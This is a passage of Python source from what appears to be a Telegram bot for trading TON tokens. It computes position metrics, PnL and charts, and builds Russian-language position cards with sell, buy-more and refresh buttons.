async def st_model_photo(m: Message, state: FSMContext):
    if not is_admin(m.from_user.id):
        return
    try:
        os.makedirs("data/cards/models", exist_ok=True)
        if m.photo:
            src, ext = m.photo[-1], "jpg"
        else:
            doc = m.document
            if not (doc.mime_type or "").startswith("image/"):
                return
            src = doc
            ext = ((doc.file_name or "x.jpg").rsplit(".", 1)[-1] or "jpg").lower()[:4]
        p = "data/cards/models/%d.%s" % (int(time.time() * 1000), ext)
        await m.bot.download(src, destination=p)
        n = len([x for x in os.listdir("data/cards/models") if not x.startswith(".")])
        await m.reply(f"модель сохранена, в ротации {n}")
    except Exception as e:
        await m.reply(f"не вышло: {e}")
_METRICS: dict = {}
_PNLC: dict = {}
_CHART: dict = {}
_CLOSES: dict = {}
_OHLC: dict = {}
_CHART_AT: dict = {}
_MBASE: dict = {}
_POOL: dict = {}


_EXC: dict = {}
_CURVE: dict = {}
_METAC: dict = {}
_USDC = {"v": 0.0, "t": 0.0}


def _hold(meta: dict) -> int:
    try:
        v = int(meta.get("holders") or 0)
    except Exception:
        return 0
    if v < 0 or v > 20_000_000:
        return 0
    return v


_FXC: dict = {}
_SYM: dict = {}
_PW_ON = [False]


async def _card_warm(uid: int, pids: list) -> None:
    """Precompute card metrics so opening from the list is instant."""
    for pid in pids:
        if any(k.startswith("%d:" % pid) for k in _METRICS):
            continue
        try:
            await pos_metrics(uid, pid)
        except Exception:
            pass


async def _pnl_warm():
    """Keep list prices and symbols warm for open positions."""
    await asyncio.sleep(4)
    while True:
        try:
            def _rows():
                c = _conn()
                try:
                    return [dict(r) for r in c.execute(
                        "SELECT * FROM positions WHERE status = 'open'"
                        " ORDER BY id DESC LIMIT 24")]
                finally:
                    c.close()
            rows = await asyncio.to_thread(_rows)
            for p in rows:
                h = _PNLC.get(p["id"])
                if h and time.time() - h[0] < 90:
                    continue
                try:
                    cur = float(await asyncio.to_thread(Pos.current_price_ton, p) or 0)
                    ent = float(p["entry_price"] or 0)
                    if not ent:
                        ent = float(await asyncio.to_thread(
                            Pos.entry_price, p["spent_lamports"], p["amount_raw"],
                            p["token_decimals"] or 9) or 0)
                    if cur and ent:
                        dd = (cur - ent) / ent * 100
                        _PNLC[p["id"]] = (time.time(), " %s%.0f%%"
                                          % ("+" if dd >= 0 else "", dd), dd)
                except Exception:
                    pass
            for p in rows:
                m = p["mint"]
                if m in _SYM:
                    continue
                _SYM[m] = ""
                try:
                    _h = _FXC.get(m)
                    d = _h[1] if _h else (await asyncio.to_thread(TI.fetch, m) or {})
                    bt = ((d.get("pair") or {}).get("baseToken") or {})
                    nm = (bt.get("symbol") or d.get("symbol") or d.get("name") or "").strip()
                    if nm:
                        _SYM[m] = nm[:14]
                except Exception:
                    pass
        except Exception:
            pass
        await asyncio.sleep(20)


async def pos_metrics(uid: int, pid: int, tf: str = "15"):
    key = "%d:%s" % (pid, tf)
    hit = _METRICS.get(key)
    if hit and time.time() - hit[0] < 30:
        return hit[1]

    def q():
        c = _conn()
        try:
            r = c.execute("SELECT p.*, w.address, w.chain AS wchain FROM positions p"
                          " JOIN wallets w ON w.id = p.wallet_id WHERE p.id = ?", (pid,)).fetchone()
            return dict(r) if r else None
        finally:
            c.close()
    pos = await asyncio.to_thread(q)
    if not pos:
        return None
    mint = pos["mint"]

    async def _meta():
        hit = _METAC.get(mint)
        if hit and time.time() - hit[0] < 90:
            return hit[1]
        try:
            v = await asyncio.to_thread(TT.token_meta, mint)
        except Exception:
            v = {}
        _METAC[mint] = (time.time(), v)
        return v

    async def _px():
        try:
            return float((await asyncio.to_thread(TI.snapshot, mint) or {}).get("price") or 0)
        except Exception:
            return 0.0

    async def _usd():
        if _USDC["t"] and time.time() - _USDC["t"] < 30:
            return _USDC["v"]
        try:
            v = float(await asyncio.to_thread(ton.price_usd))
        except Exception:
            v = 0.0
        if v > 0:
            _USDC["v"], _USDC["t"] = v, time.time()
        return v

    async def _ex():
        hit = _EXC.get(mint)
        if hit and time.time() - hit[0] < 45:
            return hit[1]
        try:
            v = await asyncio.to_thread(TI.extra, mint)
        except Exception:
            v = {}
        _EXC[mint] = (time.time(), v)
        return v

    async def _bal():
        try:
            return float(await asyncio.to_thread(ton.balance, pos["address"]))
        except Exception:
            return 0.0

    async def _taxf():
        hit = _CURVE.get(mint)
        if hit and time.time() - hit[0] < 15:
            return hit[1]
        try:
            v = await asyncio.to_thread(Pos.curve_info, mint)
        except Exception:
            v = (0, 0.0)
        _CURVE[mint] = (time.time(), v)
        return v

    meta, usd = await asyncio.gather(_meta(), _usd())
    _bl = 0.0
    _pt1 = 0.0
    _fx = {}
    if (TT._CURVE_C.get(mint) or (0, False))[1]:
        ex = (_EXC.get(mint) or (0, {}))[1] or {}
    else:
        async def _fxg():
            _h = _FXC.get(mint)
            if _h and time.time() - _h[0] < 300:
                return _h[1]
            try:
                _v = await asyncio.wait_for(asyncio.to_thread(TI.fetch, mint), 2.0) or {}
            except Exception:
                _v = {}
            if _v:
                if len(_FXC) > 400:
                    _FXC.clear()
                _FXC[mint] = (time.time(), _v)
            return _v

        _r1, _r2, _r3 = await asyncio.gather(
            asyncio.wait_for(_ex(), 1.5), _bal(), _fxg(), return_exceptions=True)
        _fx = _r3 if isinstance(_r3, dict) else ((_FXC.get(mint) or (0, {}))[1])
        ex = _r1 if isinstance(_r1, dict) else ((_EXC.get(mint) or (0, {}))[1] or {})
        try:
            _bl = float(_r2)
        except Exception:
            _bl = 0.0
        _pt1 = 0.0
    _cv = _CURVE.get(mint)
    _tax, _liq_ton = (_cv[1] if _cv else (0, 0.0))
    asyncio.create_task(_taxf())
    _pv = _pt1
    if _pv <= 0:
        try:
            _pv = float(await asyncio.to_thread(Pos.current_price_ton, pos) or 0)
        except Exception:
            _pv = 0.0
    if _pv <= 0:
        try:
            _sn = float((await asyncio.to_thread(TI.snapshot, mint) or {}).get("price") or 0)
        except Exception:
            _sn = 0.0
        if _sn > 0 and usd:
            _pv = _sn / usd
    px = (_pv * usd) if _pv > 0 else float(ex.get("price") or 0)
    bal = _bl
    dec = int(meta.get("decimals") or pos.get("token_decimals") or 9)
    spent = int(pos["spent_lamports"] or 0) / LAMPORTS
    tok = int(pos["amount_raw"] or 0) / (10 ** dec)
    _pt0 = 0.0
    worth = 0.0
    gross = 0.0
    # котировка пула важнее снапшота: по dedust-токенам он отстаёт в разы
    _gq = 0.0
    try:
        _gq = float(await asyncio.to_thread(Pos.current_gross, None, pos) or 0)
    except Exception:
        _gq = 0.0
    if _gq > 0:
        gross = _gq
        worth = gross * 0.975
    if usd and px > 0 and gross <= 0:
        gross = tok * px / usd
        worth = gross * 0.975
    if not worth:
        try:
            _pt0 = float(await asyncio.to_thread(Pos.current_price_ton, pos))
        except Exception:
            _pt0 = 0.0
        try:
            worth = float(await asyncio.to_thread(Pos.current_value, None, pos))
        except Exception:
            worth = 0.0
        try:
            gross = float(await asyncio.to_thread(Pos.current_gross, None, pos))
        except Exception:
            gross = 0.0
        if px <= 0 and _pt0 > 0 and usd:
            px = _pt0 * usd
        if worth <= 0 and usd and px:
            worth = (tok * px / usd) * 0.975
    if worth <= 0:
        worth = spent
    pnl = ((gross - spent) / spent * 100) if (spent and gross > 0) else 0.0
    _ss = int(pos["spent_start"] or 0) / LAMPORTS
    _as = int(pos["amount_start"] or 0) / (10 ** dec)
    _e_ton0 = (_ss / _as) if (_ss > 0 and _as > 0) else ((spent / tok) if tok else 0.0)
    # первые 120 с цена входа маргинальная: внешний источник цены даёт
    # фантомный плюс на только что открытой позиции
    _age = 1e9
    try:
        _ac = _conn()
        _age = float(_ac.execute(
            "SELECT (julianday('now') - julianday(?)) * 86400 FROM positions WHERE id = ?",
            (pos["opened_at"], pid)).fetchone()[0] or 0.0)
        _ac.close()
    except Exception:
        _age = 1e9
    _fresh = _age < 120
    if _fresh and _e_ton0 > 0:
        _pv = _e_ton0
    if (not _fresh) and tok > 0 and gross > 0:
        _pv = gross / tok
    if _pv <= 0:
        try:
            _pv = float(_pt0 or ((px / usd) if (usd and px) else 0.0) or 0.0)
        except Exception:
            _pv = 0.0
    if _pv <= 0 and worth > 0 and tok and gross > 0:
        _pv = worth / tok
    if _e_ton0 > 0 and _pv > 0:
        pnl = (_pv / _e_ton0 - 1.0) * 100.0
    if (not _fresh) and gross > 0 and tok > 0 and _pv > 0:
        _pg = gross / tok
        if _pg > 0 and (_pv / _pg > 1.6 or _pg / _pv > 1.6):
            _pv = _pg
            if _e_ton0 > 0:
                pnl = (_pv / _e_ton0 - 1.0) * 100.0
    _pc = _PNLC.get(pid)
    if _pc and time.time() - _pc[0] < 120 and _pv <= 0:
        pnl = _pc[2]
    if _pv > 0:
        _pxt = _pv
    if _pv > 0 and _e_ton0 > 0:
        if len(_PNLC) > 500:
            _PNLC.clear()
        _PNLC[pid] = (time.time(), " %s%.0f%%" % ("+" if pnl >= 0 else "", pnl), pnl)
    if spent:
        gross = spent * (1.0 + pnl / 100.0)
        worth = gross * 0.975
    if int(pos["amount_raw"] or 0) == 0 and int(pos["spent_start"] or 0) > 0:
        _ss1 = int(pos["spent_start"] or 0) / LAMPORTS
        _pl1 = int(pos.get("pnl_lamports") or 0) / LAMPORTS
        spent = _ss1
        tok = int(pos.get("amount_start") or 0) / (10 ** dec)
        worth = _ss1 + _pl1
        gross = worth
        pnl = (_pl1 / _ss1 * 100.0) if _ss1 else 0.0
    data = []
    closes = []
    if time.time() - (_CLOSES.get("_at:" + mint) or 0) > 45:
        try:
            async def _src(fn, *a):
                try:
                    return await asyncio.wait_for(asyncio.to_thread(fn, *a), 2.2)
                except Exception:
                    return []

            async def _smp0():
                pool = ex.get("pair") or ""
                data = _s0
                if pool:
                    if len(_s0) < 12:
                        _r = await asyncio.gather(
                            _src(CH.candles, pool, tf, 90, "ton"),
                            _src(CH._dex_candles, pool, tf, 90))
                        for _d in _r:
                            if len(_d) > len(data):
                                data = _d
                        if len(data) < 12:
                            for _alt in ("5", "15", "1"):
                                if str(_alt) == str(tf):
                                    continue
                                _d2 = await _src(CH.candles, pool, _alt, 90, "ton")
                                _k2 = max(1, int(CH._SECS.get(tf, 900) / CH._SECS.get(_alt, 60)))
                                if _d2 and _k2 > 1:
                                    _d2 = CH._agg(_d2, _k2)
                                if len(_d2) > len(data):
                                    data = _d2
                                if len(data) >= 12:
                                    break
                if not data and pool:
                    _p2 = ""
                    try:
                        _p2 = await asyncio.wait_for(
                            asyncio.to_thread(CH.resolve, mint, "ton"), 1.5)
                    except Exception:
                        _p2 = ""
                    if _p2 and _p2 != pool:
                        _d4 = await _src(CH.candles, _p2, tf, 90, "ton")
                        if len(_d4) > len(data):
                            data = _d4
            if not data and spent and tok:
                _ep0 = spent / tok
                _cp0 = _ep0 * (1 + (pnl or 0) / 100)
                data = [{"o": _ep0, "h": _ep0, "l": _ep0, "c": _ep0},
                        {"o": _cp0, "h": _cp0, "l": _cp0, "c": _cp0}]
            closes = [float(x["c"]) for x in data if "c" in x]
        except Exception:
            closes = []
        if closes:
            _CLOSES[mint] = closes
            _CLOSES["_at:" + mint] = time.time()
    if not closes:
        closes = _CLOSES.get(mint) or []
    lo24 = min([float(x["l"]) for x in data if x.get("l")] or closes or [px or 0.0])
    hi24 = max([float(x["h"]) for x in data if x.get("h")] or closes or [px or 0.0])
    dur = ""
    try:
        c = _conn()
        m = c.execute("SELECT CAST((julianday('now') - julianday(?)) * 1440 AS INT)",
                      (pos["opened_at"],)).fetchone()[0]
        c.close()
        m = int(m or 0)
        dur = ("%d мин" % m) if m < 60 else ("%d ч %d мин" % (m // 60, m % 60))
    except Exception:
        dur = ""
    if data:
        _OHLC[mint] = data
    ohlc = data or _OHLC.get(mint) or []
    _pxt = float(_pv or _pt0 or ((px / usd) if (usd and px) else 0.0) or 0.0)
    if _pxt <= 0:
        try:
            if ohlc:
                _pxt = float(ohlc[-1].get("c") or 0)
            elif closes:
                _pxt = float(closes[-1])
        except Exception:
            _pxt = 0.0
    out = {"mint": mint, "uid": uid,
           "tok0": (int(pos.get("amount_start") or pos["amount_raw"] or 0) / (10 ** dec)), "sym": (meta.get("symbol") or "").upper() or short(mint, 5),
           "name": meta.get("name") or "", "img": meta.get("image") or "",
           "dec": dec, "tok": tok, "spent": spent, "px": px, "usd": usd,
           "src": (pos.get("source") or ""),
           "src_addr": (pos.get("source_addr") or ""),
           "entry": Pos.usd_entry(pos, usd) or ((spent * usd / tok) if tok else 0.0), "worth": worth, "gross": gross, "pnl": pnl,
           "entry_ton": float(_e_ton0 or ((spent / tok) if tok else 0.0)),
           "tax": _tax, "liq_ton": _liq_ton,
           "out25": worth * 0.25, "out50": worth * 0.5, "out100": worth,
           "px_ton": _pxt,
           "closes": closes, "dur": dur, "tz": tz_of(uid), "holders": _hold(meta),
           "ex": ex, "bal": bal, "lo24": lo24, "hi24": hi24, "ohlc": ohlc,
           "top10": _fx.get("top10"), "lp": _fx.get("lp_locked"),
           "safety": (TI.verdict(_fx)[0] if _fx else ""),
           "buys": (((_fx.get("pair") or {}).get("txns") or {}).get("h24") or {}).get("buys"),
           "sells": (((_fx.get("pair") or {}).get("txns") or {}).get("h24") or {}).get("sells")}
    _METRICS[key] = (time.time(), out)
    return out


def _kfmt(v):
    v = float(v or 0)
    if v >= 1e9:
        return "%.1fB" % (v / 1e9)
    if v >= 1e6:
        return "%.1fM" % (v / 1e6)
    if v >= 1e3:
        return "%.1fK" % (v / 1e3)
    return "%.0f" % v


def _range_bar(lo: float, hi: float, entry: float, cur: float) -> str:
    n = 12
    rng = (hi - lo) or 1.0

    def idx(v):
        return max(0, min(n - 1, int(round((v - lo) / rng * (n - 1)))))

    cells = ["▬"] * n
    cells[idx(entry)] = "▲"
    cells[idx(cur)] = "◆" if cells[idx(cur)] == "▲" else "●"
    return "".join(cells)


def _tokf(v: float) -> str:
    if v >= 1000:
        return "{:,.0f}".format(v).replace(",", " ")
    if v >= 1:
        return "{:,.4f}".format(v)
    return CH._pxf(v)


def pos_caption(m) -> str:
    rng_pct = 0.0
    if m["hi24"] > m["lo24"]:
        rng_pct = max(0.0, min(100.0, (m["px"] - m["lo24"]) / (m["hi24"] - m["lo24"]) * 100))
    _d = Pos.ton_delta(m["spent"], m.get("gross") or m["worth"])
    cap = (f"{em('diamond','💎')} <b>{'+' if _d >= 0 else '−'}"
           f"{sol_str(abs(_d))} TON</b>\n")
    if m.get("src") == "копия" and m.get("src_addr"):
        cap += "копия <code>%s</code>\n" % short(m["src_addr"], 6)
    rows = []

    def _ex(v):
        try:
            return "{:,}".format(int(v)).replace(",", " ")
        except Exception:
            return "—"
    rows.append(("MC", ("$" + _ex(m["ex"]["mcap"])) if m["ex"].get("mcap") else "—"))
    rows.append(("Ликв", ("$" + _ex(m["ex"]["liq"])) if m["ex"].get("liq") else "—"))
    rows.append(("Объём", ("$" + _ex(m["ex"]["vol24"])) if m["ex"].get("vol24") else "—"))
    rows.append(("Холдеры", _ex(m["holders"]) if m["holders"] else "—"))
    _en = float(m.get("entry_ton") or 0)
    if _en <= 0 and m.get("spent") and m.get("tok"):
        _en = float(m["spent"]) / float(m["tok"])
    rows.append(("Вход", ("%s TON" % CH._pxf(_en)) if _en > 0 else "—"))
    rows.append(("Цена", "%s TON" % CH._pxf(float(m.get("px_ton") or 0))))
    if m["dur"]:
        rows.append(("Держу", m["dur"]))
    if m.get("tok0"):
        rows.append(("Токенов", "%s \u2192 %s" % (_tokf(m["tok0"]), _tokf(m["tok"]))))
    if rows:
        _tokrow = [r for r in rows if r[0] == "Токенов"]
        _rest = [r for r in rows if r[0] != "Токенов"]
        for _i in range(0, len(_rest), 2):
            cap += "   ".join("<i>%s</i> <b>%s</b>" % (k, v) for k, v in _rest[_i:_i + 2]) + "\n"
        for _k, _v in _tokrow:
            cap += "<i>%s</i> <b>%s</b>\n" % (_k, _v)
    cap += "<code>%s</code> %d%%\n<i>▲ вход · ● цена</i>" % (
        _range_bar(m["lo24"], m["hi24"], m["entry"], m["px"]), int(rng_pct))
    cap += "\n<i>обновлено %s</i>" % time.strftime("%H:%M:%S", time.gmtime(time.time() + tz_of(m.get("uid") or 0) * 60))
    return cap


async def ton_pos_card(uid: int, pid: int, sig: str = "", fresh: bool = False):
    STATE_DATA.setdefault(uid, {})["scr"] = "card"
    if fresh:
        for _k in [k for k in list(_METRICS) if k.startswith("%d:" % pid)]:
            _METRICS.pop(_k, None)
        _CHART.pop("c:%d" % pid, None)
        _CHART_AT.pop("c:%d" % pid, None)
    _mk = "%d:15" % pid
    _hitm = _METRICS.get(_mk)
    if _hitm:
        m = _hitm[1]
        if time.time() - _hitm[0] > 20:
            asyncio.create_task(pos_metrics(uid, pid))
    else:
        m = await pos_metrics(uid, pid)
    if not m:
        return "", "позиция не найдена", kb_back()
    cap = pos_caption(m)

    def _lim():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            return _limits(c, cl["id"])
        finally:
            c.close()
    try:
        lim = await asyncio.to_thread(_lim)
    except Exception:
        lim = {}
    _sl = lim.get("stop_loss_pct") or 0
    _tp = lim.get("take_profit_pct") or 0
    _tr = lim.get("trail_pct") or 0
    if _sl or _tp or _tr:
        cap += "\n<i>авто: стоп %s · тейк %s%s</i>" % (
            f"{_sl:g}%" if _sl else "выкл", f"{_tp:g}%" if _tp else "выкл",
            (" · трейл %g%%" % _tr) if _tr else "")
    else:
        cap += "\n<i>авто выкл</i>"
    path = ""
    _ck = "c:%d:%s" % (pid, locals().get("tf", ""))
    hit = _CHART.get(_ck)
    _stale = time.time() - _CHART_AT.get(_ck, 0) >= 45
    if hit and not _stale:
        path = hit
    if not path:
        rng_pct = 0.0
        if m["hi24"] > m["lo24"]:
            rng_pct = max(0.0, min(100.0, (m["px"] - m["lo24"]) / (m["hi24"] - m["lo24"]) * 100))
        info = {"mcap": m["ex"].get("mcap"), "liq": m["ex"].get("liq"),
                "vol24": m["ex"].get("vol24"), "holders": m["holders"], "dur": m["dur"],
                "lo24": m["lo24"], "hi24": m["hi24"],
                "rng": rng_pct, "bar": _range_bar(m["lo24"], m["hi24"], m["entry"], m["px"]),
                "top10": m.get("top10"), "lp": m.get("lp"),
                "buys": m.get("buys"), "sells": m.get("sells")}
        try:
            _en0 = float(m["entry_ton"] or 0)
            if _en0 <= 0 and m.get("entry") and m.get("usd"):
                _en0 = float(m["entry"]) / float(m["usd"])
            if _en0 <= 0 and m.get("tok") and m.get("spent"):
                _en0 = float(m["spent"]) / float(m["tok"])
            path = await asyncio.to_thread(CH.pos_png, m["pnl"], m["spent"], m["tok"], unit_of("ton"),
                                            m["sym"], sig, m["name"], m["img"],
                                            _en0, m["px_ton"],
                                            m["ohlc"], m["dur"], "", info,
                                            worth=m.get("gross") or m["worth"], tz=m["tz"], w=1000, h=1180)
        except Exception:
            path = ""
    if path:
        if not _stale:
            _CHART[_ck] = path
            _CHART_AT[_ck] = time.time()
    else:
        path = _CHART.get(pid) or ""
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [Btn("Продать", f"sl:{pid}", "sell", "danger"),
         Btn("Докупить", f"ad:{pid}", "buy", "success")],
        [Btn("25%", f"sp:25:{pid}", "coin", "primary"), Btn("50%", f"sp:50:{pid}", "coin", "primary"),
         Btn("100%", f"sp:100:{pid}", "coin", "danger")],
        [Btn("График", f"ch:{pid}", "hist", "primary"),
         Btn("Лимиты", "m:lim", "shield", "primary")],
        [Btn("Обновить", f"pr:{pid}", "bolt", "primary")],
        [Btn("К позициям", "m:pos", "back", "primary")],
        [Btn("Меню", "m:main", "home", "primary")]])
    if m.get("mint"):
        _kr = list(kb.inline_keyboard)
        _kr.insert(len(_kr) - 1,
                   [Btn("Адрес", None, "logo", "primary",
                        None, None, None, m["mint"])])
        kb = InlineKeyboardMarkup(inline_keyboard=_kr)
    asyncio.create_task(_warm(pid))
    return path, cap, kb
@dp.callback_query(F.data.startswith("ad:"))
async def cb_pos_add(cb: CallbackQuery, state: FSMContext):
    uid = cb.from_user.id
    pid = int(cb.data[3:])

    def q():
        c = _conn()
        try:
            r = c.execute("SELECT mint FROM positions WHERE id = ?", (pid,)).fetchone()
            return r[0] if r else None
        finally:
            c.close()

    mint = await asyncio.to_thread(q)
    if not mint:
        await cb.answer()
        await screen_stale(cb.bot, uid, cb.message.chat.id)
        return
    info = await asyncio.to_thread(TI.fetch, mint)
    d = STATE_DATA.setdefault(uid, {})
    d.update({"mint": mint, "info": info, "force": False, "pos_id": pid})
    await cb_card_buy(cb, state)


@dp.callback_query(F.data.startswith("sl:"))
async def cb_sell_menu(cb: CallbackQuery, state: FSMContext):
    uid = cb.from_user.id
    pid = int(cb.data[3:])
    await cb.answer()
    STATE_DATA.setdefault(uid, {})["pos_id"] = pid
    m = await pos_metrics(uid, pid)
    if not m:
        await render(cb.bot, cb.message.chat.id, uid, "позиция не найдена", kb_back())
        return
    await render(cb.bot, cb.message.chat.id, uid,
                 f"{em('sell','🔴')} <b>Продать {m['sym']}</b>\n{DIV}\n"
                 f"в позиции <b>{m['worth']:.6f} TON</b> · PnL <b>{m['pnl']:+.2f}%</b>\n{DIV}\n"                 f"25% ≈ {m['worth'] * 0.25:.4f} · 50% ≈ {m['worth'] * 0.5:.4f}"
                 f" · 100% ≈ {m['worth']:.4f} TON\n{DIV}\n"
                 "<i>сколько продаём?</i>",
                 InlineKeyboardMarkup(inline_keyboard=[
                     [Btn("25%", "sp:25", "coin", "primary"), Btn("50%", "sp:50", "coin", "primary"),
                      Btn("100%", "sp:100", "coin", "danger")],
                     [Btn("Своя доля", "sp:x", "set", "primary")],
                     [Btn("Назад", f"pr:{pid}", "home", "primary")]]))


_AUTO: dict = {}


def _auto_stop(uid: int):
    hit = _AUTO.pop(uid, None)
    if hit:
        hit[1].cancel()


def _auto_start(bot, uid: int, chat_id: int, pid: int):
    _auto_stop(uid)
    mid0 = MID.get(uid)

    async def _loop():
        try:
            for _ in range(20):
                await asyncio.sleep(45)
                if STATE_DATA.get(uid, {}).get("pos_id") != pid:
                    return
                if MID.get(uid) != mid0:
                    return
                if STATE_DATA.get(uid, {}).get("hold"):
                    continue
                path, cap, kb = await ton_pos_card(uid, pid)
                if path:
                    await render(bot, chat_id, uid, cap, kb, img=path)
                else:
                    await render(bot, chat_id, uid, cap, kb)
        except asyncio.CancelledError:
            raise
        except Exception:
            pass
    _AUTO[uid] = (pid, asyncio.create_task(_loop()))


@dp.callback_query(F.data.startswith("pr:"))
async def cb_pos_refresh(cb: CallbackQuery):
    uid = cb.from_user.id
    pid = int(cb.data[3:])
    await cb.answer("обновляю…")
    STATE_DATA.setdefault(uid, {})["pos_id"] = pid
    STATE_DATA.setdefault(uid, {}).pop("hold", None)
    path, cap, kb = await ton_pos_card(uid, pid, fresh=True)
    if path:
        await render(cb.bot, cb.message.chat.id, uid, cap, kb, img=path)
    else:
        await render(cb.bot, cb.message.chat.id, uid, cap, kb)
    _auto_start(cb.bot, uid, cb.message.chat.id, pid)

    async def _bg():
        try:
            await asyncio.sleep(0.15)
            p2, c2, k2 = await ton_pos_card(uid, pid, fresh=True)
            if p2:
                await render(cb.bot, cb.message.chat.id, uid, c2, k2, img=p2)
            else:
                await render(cb.bot, cb.message.chat.id, uid, c2, k2)
        except Exception:
            pass
    asyncio.create_task(_bg())


@dp.errors()
async def _on_err(event):
    import traceback
    try:
        with open("/tmp/bot_err.log", "a") as f:
            f.write("".join(traceback.format_exception(
                type(event.exception), event.exception, event.exception.__traceback__)) + "\n")
    except Exception:
        pass
    return True


def chart_caption(m) -> str:
    _d = Pos.ton_delta(m["spent"], m.get("gross") or m["worth"])
    _tag = ("🎯 снайп" if m.get("src") == "снайп"
            else "📡 копия" if m.get("src") else "")
    head = f"<b>{m['sym']}/TON</b>" + (f" · {_tag}" if _tag else "")

    def _ex(v):
        try:
            return "{:,}".format(int(v)).replace(",", " ")
        except Exception:
            return "—"
    _en = float(m.get("entry_ton") or 0)
    if _en <= 0 and m.get("spent") and m.get("tok"):
        _en = float(m["spent"]) / float(m["tok"])
    cap = (head + "\n"
           f"{em('diamond','💎')} <b>{'+' if _d >= 0 else '−'}{sol_str(abs(_d))} TON</b>"
           f" · <b>{m['pnl']:+.2f}%</b>\n")
    cap += ("<i>MC</i> <b>%s</b>   <i>Ликв</i> <b>%s</b>\n"
            % (("$" + _ex(m["ex"]["mcap"])) if m["ex"].get("mcap") else "—",
               ("$" + _ex(m["ex"]["liq"])) if m["ex"].get("liq") else "—"))
    cap += ("<i>Объём</i> <b>%s</b>   <i>Холдеры</i> <b>%s</b>\n"
            % (("$" + _ex(m["ex"]["vol24"])) if m["ex"].get("vol24") else "—",
               _ex(m["holders"]) if m["holders"] else "—"))
    cap += ("<i>Вход</i> <b>%s</b>   <i>Цена</i> <b>%s</b>\n"
            % (("%s TON" % CH._pxf(_en)) if _en > 0 else "—",
               "%s TON" % CH._pxf(float(m.get("px_ton") or 0))))
    if m.get("liq_ton"):
        cap += "<i>Ликвидность</i> <b>%.3f TON</b>\n" % float(m["liq_ton"])
    if m.get("out25") or m.get("out50") or m.get("out100"):
        cap += "<i>Выход 25/50/100%%</i> <b>%.4f / %.4f / %.4f TON</b>\n" % (
            float(m.get("out25") or 0), float(m.get("out50") or 0),
            float(m.get("out100") or 0))
    if m.get("tax"):
        cap += "<i>Налог на выход</i> <b>%g%%</b>\n" % (float(m["tax"]) / 100)
    if m["hi24"] > m["lo24"]:
        _r = max(0.0, min(100.0, (m["px"] - m["lo24"]) / (m["hi24"] - m["lo24"]) * 100))
        cap += "<code>%s</code> %d%%\n" % (
            _range_bar(m["lo24"], m["hi24"], m["entry"], m["px"]), int(_r))
    if m["dur"]:
        cap += "<i>Держу</i> <b>%s</b>\n" % m["dur"]
    if m.get("tok"):
        cap += "<i>Позиция</i> <b>%.6f TON · %s шт</b>\n" % (
            float(m["worth"]), _tokf(m["tok"]))
    cap += "<i>обновлено %s</i>" % time.strftime(
        "%H:%M:%S", time.gmtime(time.time() + (m.get("tz") or 180) * 60))
    return cap


async def _warm(pid: int, tf: str = "15"):
    try:
        hit = _METRICS.get("%d:%s" % (pid, tf))
        if not hit:
            return
        m = hit[1]
        ck = pid
        ck2 = "%d:%s" % (pid, tf)
        if _CHART.get(ck) and time.time() - _CHART_AT.get(ck, 0) < 25:
            return
        pool = m["ex"].get("pair") or await asyncio.to_thread(CH.resolve, m["mint"], "ton")
        try:
            data = (await asyncio.wait_for(
                asyncio.to_thread(CH.candles, pool, tf, 90, "ton"), 3.0)) if pool else []
        except Exception:
            data = []
        if len(data) < 20:
            def _smp():
                _c = _conn()
                try:
                    return Pos.candles_from_samples(_c, m["mint"], int(tf))
                finally:
                    _c.close()
            _s = await asyncio.to_thread(_smp)
            if len(_s) > len(data):
                data = _s
        if not data and m["px"] and m["entry"]:
            data = [{"o": m["entry"], "h": m["entry"], "l": m["entry"], "c": m["entry"]},
                    {"o": m["entry"], "h": m["px"], "l": m["px"], "c": m["px"]}]
        if not data:
            return
        dist = ((m["px"] - m["entry"]) / m["entry"] * 100) if m["entry"] else 0.0
        info = {"lo24": m["lo24"], "hi24": m["hi24"], "vol24": m["ex"].get("vol24"),
                "liq": m["ex"].get("liq"), "mcap": m["ex"].get("mcap"),
                "holders": m["holders"], "dist": dist,
                "tax": m.get("tax") or 0, "liq_ton": m.get("liq_ton") or 0,
                "out25": m.get("out25") or 0, "out50": m.get("out50") or 0,
                "out100": m.get("out100") or 0}
        pth = await asyncio.to_thread(CH.pos_chart, data,
                                      m["entry_ton"], m["px_ton"], m["sym"], tf,
                                      m["pnl"], m["spent"], m["worth"], w=1000, h=1180, info=info)
        _CHART[ck] = pth
        _CHART[ck2] = pth
        _CHART_AT[ck] = time.time()
        _CHART_AT[ck2] = time.time()
    except Exception:
        pass


@dp.callback_query(F.data.startswith("ch:") | F.data.startswith("cr:"))
async def cb_pos_chart(cb: CallbackQuery):
    uid = cb.from_user.id
    parts = cb.data.split(":")
    pid = int(parts[1])
    tf = parts[2] if len(parts) > 2 and parts[2] in ("5", "15", "60", "240") else "15"
    is_ref = parts[0] == "cr"
    await cb.answer("открываю график…")
    STATE_DATA.setdefault(uid, {})["pos_id"] = pid
    STATE_DATA.setdefault(uid, {})["hold"] = True
    _bk = _MBASE.get(pid)
    if _bk and time.time() - _bk[0] < 45:
        m = _bk[1]
    else:
        m = await pos_metrics(uid, pid, tf)
        if m:
            _MBASE[pid] = (time.time(), m)
    if not m:
        await render(cb.bot, cb.message.chat.id, uid, "позиция не найдена", kb_back())
        return
    ck = "%d:%s" % (pid, tf)
    path = ""
    if not is_ref and time.time() - _CHART_AT.get(ck, 0) < 40:
        path = _CHART.get(ck) or ""
    if not path:
        try:
            def _smp():
                _c = _conn()
                try:
                    return Pos.candles_from_samples(_c, m["mint"], int(tf))
                finally:
                    _c.close()
            data = await asyncio.to_thread(_smp)
            if len(data) < 20:
                pool = m["ex"].get("pair") or _POOL.get(m["mint"], "")
                if not pool:
                    try:
                        pool = await asyncio.wait_for(
                            asyncio.to_thread(CH.resolve, m["mint"], "ton"), 1.5)
                    except Exception:
                        pool = ""
                    if pool:
                        _POOL[m["mint"]] = pool
                if pool:
                    try:
                        _g = await asyncio.wait_for(
                            asyncio.to_thread(CH.candles, pool, tf, 90, "ton"), 8.0)
                    except Exception:
                        _g = []
                    if len(_g) > len(data):
                        data = _g
            if not data and m["px"] and m["entry"]:
                data = [{"o": m["entry"], "h": m["entry"], "l": m["entry"], "c": m["entry"]},
                        {"o": m["entry"], "h": m["px"], "l": m["px"], "c": m["px"]}]
            if data:
                dist = ((m["px"] - m["entry"]) / m["entry"] * 100) if m["entry"] else 0.0
                info = {"lo24": m["lo24"], "hi24": m["hi24"], "vol24": m["ex"].get("vol24"),
                        "liq": m["ex"].get("liq"), "mcap": m["ex"].get("mcap"),
